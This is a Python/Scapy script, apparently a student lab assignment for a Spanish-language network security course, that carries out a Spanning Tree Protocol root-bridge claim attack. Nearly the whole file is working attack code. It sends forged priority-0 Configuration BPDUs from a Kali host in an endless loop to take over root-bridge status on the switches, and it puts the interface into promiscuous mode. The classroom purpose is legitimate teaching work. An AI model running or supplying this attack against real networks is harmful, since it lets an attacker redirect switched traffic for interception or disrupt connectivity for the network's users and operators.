#!/usr/bin/env python3
# ==============================================================================
# Ataque STP Claim Root Attack - Robo de Root Bridge
# Autor     : Emmanuel Orlando Rodriguez
# Matricula : 2025-0798
# Asignatura: Seguridad en Redes
# Fecha     : Junio 2026
# Script    : EmmanuelRodriguez_2025-0798_stp_root_P2.py
# ==============================================================================
#
# DESCRIPCION:
#   Este script implementa un ataque STP Root Claim usando la capa STP
#   nativa de Scapy (mas confiable que construir el BPDU manualmente).
#   Envia BPDUs Configuration con prioridad 0 y Extended System ID correcto
#   (priority + VLAN ID) para que Kali sea elegido Root Bridge por todos
#   los switches de la red.
#
# CORRECCIONES vs version anterior:
#   - Usa Scapy STP layer en vez de struct.pack manual (evita frames malformados)
#   - Incluye LLC(dsap=0x42, ssap=0x42, ctrl=3) correctamente
#   - Bridge ID usa Extended System ID: (prioridad & 0xF000) | (vlan & 0x0FFF)
#   - Verifica que la interfaz este UP antes de enviar
#   - Muestra confirmacion con tcpdump-style counter
#
# USO:
#   sudo python3 EmmanuelRodriguez_2025-0798_stp_root_P2.py
#
# REQUISITOS:
#   - Kali Linux con Python 3.x
#   - Libreria Scapy: sudo apt install python3-scapy
#   - Permisos root (sudo)
#   - Conectividad de capa 2 con los switches
#   - Dos switches en la topologia con STP activo
# ==============================================================================

import sys
import time
import signal
import subprocess
from scapy.all import Ether, LLC, STP, sendp, conf, get_if_hwaddr

# ==============================================================================
# CONFIGURACION — ajusta IFACE segun tu interfaz real
# ==============================================================================
IFACE      = "eth1"   # <-- cambia a eth1, ens33, ens3, etc segun "ip link show"
VLAN_ID    = 1        # VLAN objetivo
HELLO_TIME = 2        # segundos entre BPDUs
MAX_BPDUS  = 0        # 0 = infinito

# Extended System ID: los bits altos son la prioridad, los bajos el VLAN ID
# Prioridad 0 + VLAN 1 = 0x0001  (ESW1 tipicamente tiene 4096 + 1 = 0x1001)
ROOT_BRIDGE_ID  = (0 & 0xF000) | (VLAN_ID & 0x0FFF)   # = 1
OWN_BRIDGE_ID   = (0 & 0xF000) | (VLAN_ID & 0x0FFF)   # = 1

# ==============================================================================
# ESTADO GLOBAL
# ==============================================================================
sent       = 0
start_time = None

# ==============================================================================
# UTILIDADES
# ==============================================================================

def check_interface(iface):
    """Verifica que la interfaz exista y este UP. Si esta DOWN, la levanta."""
    try:
        mac = get_if_hwaddr(iface)
    except Exception:
        print(f"\n[!] ERROR: La interfaz '{iface}' no existe.")
        print(f"[!] Interfaces disponibles:")
        subprocess.run(["ip", "-br", "link", "show"], check=False)
        print(f"\n[!] Edita IFACE en el script con la interfaz correcta.")
        sys.exit(1)

    # Intentar levantar la interfaz si esta DOWN
    result = subprocess.run(
        ["ip", "link", "show", iface],
        capture_output=True, text=True
    )
    if "DOWN" in result.stdout or "state DOWN" in result.stdout:
        print(f"[~] Interfaz {iface} esta DOWN — levantando...")
        subprocess.run(["ip", "link", "set", iface, "up"], check=False)
        subprocess.run(["ip", "link", "set", iface, "promisc", "on"], check=False)
        time.sleep(1)

    return mac


def build_frame(src_mac):
    """
    Construye el frame STP usando las capas nativas de Scapy.

    Estructura del frame:
      Ethernet 802.3  → dst: 01:80:c2:00:00:00 (multicast STP)
      LLC             → dsap=0x42, ssap=0x42, ctrl=3
      STP BPDU        → Configuration Message, priority=0, rootmac=src_mac

    Los switches comparan el Bridge ID recibido con el suyo:
      Kali:  0x0001 (prioridad 0  + VLAN 1)
      ESW1:  0x1001 (prioridad 4096 + VLAN 1)  →  Kali gana (0x0001 < 0x1001)
    """
    frame = (
        Ether(dst="01:80:c2:00:00:00", src=src_mac) /
        LLC(dsap=0x42, ssap=0x42, ctrl=3) /
        STP(
            proto      = 0,           # Protocol ID: IEEE 802.1D STP
            version    = 0,           # STP clasico (no RSTP)
            bpdutype   = 0x00,        # Configuration BPDU
            bpduflags  = 0x00,        # Sin flags (no TC, no TCA)
            rootid     = ROOT_BRIDGE_ID,
            rootmac    = src_mac,     # Kali es el Root Bridge
            pathcost   = 0,           # Costo 0: somos el root
            bridgeid   = OWN_BRIDGE_ID,
            bridgemac  = src_mac,
            portid     = 0x8001,      # Puerto 1, prioridad 128
            age        = 0,
            maxage     = 20,
            hellotime  = 2,
            fwddelay   = 15
        )
    )
    return frame


def signal_handler(sig, frame):
    elapsed = time.time() - start_time if start_time else 0
    rate    = sent / elapsed if elapsed > 0 else 0
    print(f"\n\n{'='*62}")
    print(f"[*] Ataque detenido por el usuario (Ctrl+C).")
    print(f"[*] BPDUs enviados       : {sent}")
    print(f"[*] Tiempo transcurrido  : {elapsed:.1f} segundos")
    print(f"[*] Tasa promedio        : {rate:.2f} BPDUs/seg")
    print(f"{'='*62}")
    print("[!] Verifica con: 'show spanning-tree vlan 1' en ESW1 y ESW2.")
    print("[!] La topologia STP se recupera sola al detener el script.")
    sys.exit(0)


# ==============================================================================
# MAIN
# ==============================================================================

def main():
    global sent, start_time

    signal.signal(signal.SIGINT, signal_handler)
    conf.verb = 0  # Silenciar output de Scapy

    # --- Verificar interfaz ---
    src_mac = check_interface(IFACE)

    print("=" * 62)
    print("  Ataque STP Claim Root Attack  (script corregido)")
    print("  Autor     : Emmanuel Orlando Rodriguez")
    print("  Matricula : 2025-0798")
    print("=" * 62)
    print(f"[+] Interfaz          : {IFACE}")
    print(f"[+] MAC Atacante      : {src_mac}")
    print(f"[+] Root Bridge ID    : 0x{ROOT_BRIDGE_ID:04X}  "
          f"(prio=0, vlan={VLAN_ID})")
    print(f"[+] ESW1 Bridge ID    : 0x{0x1001:04X}  "
          f"(prio=4096, vlan={VLAN_ID})  ← Kali gana")
    print(f"[+] Hello Timer       : {HELLO_TIME} segundos")
    print(f"[+] Limite            : {'Infinito' if MAX_BPDUS == 0 else MAX_BPDUS} BPDUs")
    print("-" * 62)
    print("[*] Construyendo frame con capa STP nativa de Scapy...")

    frame = build_frame(src_mac)

    print(f"[*] Frame construido correctamente. Longitud: {len(frame)} bytes")
    print(f"[*] Destino multicast : 01:80:c2:00:00:00")
    print(f"[*] Enviando BPDUs... (Ctrl+C para detener)\n")
    print("[!] Para verificar efecto en tiempo real:")
    print(f"    ESW1# show spanning-tree vlan {VLAN_ID}")
    print(f"    ESW2# show spanning-tree vlan {VLAN_ID}\n")

    start_time = time.time()

    while True:
        if MAX_BPDUS > 0 and sent >= MAX_BPDUS:
            print(f"\n[+] Limite de {MAX_BPDUS} BPDUs alcanzado. Deteniendo.")
            break

        sendp(frame, iface=IFACE, verbose=False)
        sent += 1

        elapsed = time.time() - start_time
        print(
            f"[+] BPDU #{sent:>4} | "
            f"Root MAC: {src_mac} | "
            f"Bridge ID: 0x{ROOT_BRIDGE_ID:04X} | "
            f"{elapsed:.1f}s"
        )

        time.sleep(HELLO_TIME)

    # Resumen final si se llego al limite
    elapsed = time.time() - start_time
    print(f"\n[*] Completado. BPDUs enviados: {sent} en {elapsed:.1f}s")
    print("[!] Verifica con 'show spanning-tree vlan 1' en los switches.")


if __name__ == "__main__":
    main()
